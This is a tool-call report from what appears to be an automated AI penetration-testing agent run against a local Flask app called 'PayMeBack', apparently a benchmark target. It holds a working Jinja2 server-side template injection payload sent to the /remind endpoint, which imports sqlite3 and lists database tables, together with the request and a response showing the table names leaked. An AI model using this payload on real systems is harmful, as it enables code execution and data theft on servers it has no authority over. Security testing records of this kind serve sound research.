# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5mMGCqIjpgdgcqPjEL0xqKGCC
- **Identifier**: ssti_sqlite_list_tables

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
packet: "GET /remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.__import__%28%27sqlite3%27%29.connect%28%27instance/database.db%27%29.execute%28%27select%20name%20from%20sqlite_master%27%29.fetchall%28%29%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n"
query: {}
redirect-times: 0
runtime_id: feba826d-e9d7-4354-9152-9f41e7fc52dc
save-packet: true
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 1614,
  "duration_ms": 32,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:5003/remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.__import__%28%27sqlite3%27%29.connect%28%27instance/database.db%27%29.execute%28%27select%20name%20from%20sqlite_master%27%29.fetchall%28%29%7D%7D
[info] request packet (490 bytes):
GET /remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.__import__%28%27sqlite3%27%29.connect%28%27instance/database.db%27%29.execute%28%27select%20name%20from%20sqlite_master%27%29.fetchall%28%29%7D%7D HTTP/1.1
Host: 127.0.0.1:5003
Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo
Connection: close


[info] response: HTTP/1.1 200 OK (body size: 1614)
[info] request packet [size:490], full request saved to file: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/temp/http-request-876019069.txt
[info] response packet [size:2053] saved to /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/temp/http-response-3277692202.txt
[info] response packet (2053 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 08:20:56 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Set-Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORTwWJKhEV4u9Eop9iPmXPM66jbCmvKx5lf3rZiqbxYjT3kMQ1qIkxmbWYiUgEDjQ5rLtC75ijLuEWogD1Ft2qBzTNiWAqwV6BKwUiLsyk8J7umUN8MCGwCojzjebCGlrLHXlfcf43rXx_baQwxw.axUa6A.RbW2rTtXKqvij-BDeK-ExXVUgIM; HttpOnly; Path=/
Connection: close
Content-Length: 1614

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Reminder </title>
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css"> 
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <a class="navbar-brand" href="/transactions">PayMeBack</a>
        <div class="collapse navbar-collapse" id="navbarNav">
            <ul class="navbar-nav">
                
                <li class="nav-item">
                    <a class="nav-link" href="/transactions">Transactions</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/add_transaction">Add Transaction</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/logout">Logout</a>
                </li>
                
            </ul>
        </div>
    </nav>
    <div class="container mt-4">
        
<h2>Reminder</h2>
<div class="alert alert-info">
    <p> 
    Reminder will be sent on [(&amp;#39;user&amp;#39;,), (&amp;#39;sqlite_autoindex_user_1&amp;#39;,), (&amp;#39;transaction&amp;#39;,)]
    </p>
</div>
<a href="/transactions">Back to Transactions</a>

    </div>
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.9.2/dist/umd/popper.min.js"></script>
    <script src="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
</body>
</html>


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261215-160635_pid1491789/aispace/1525_session_20261215_6821b/task_plan-task16e57627-053d-4050-b1f6-aef3fa5769da_漏洞探测认证越权注入业务逻辑与文件类缺陷验证/tool_calls/16_do_http_request_ssti_sqlite_list_tables/manifest.json)
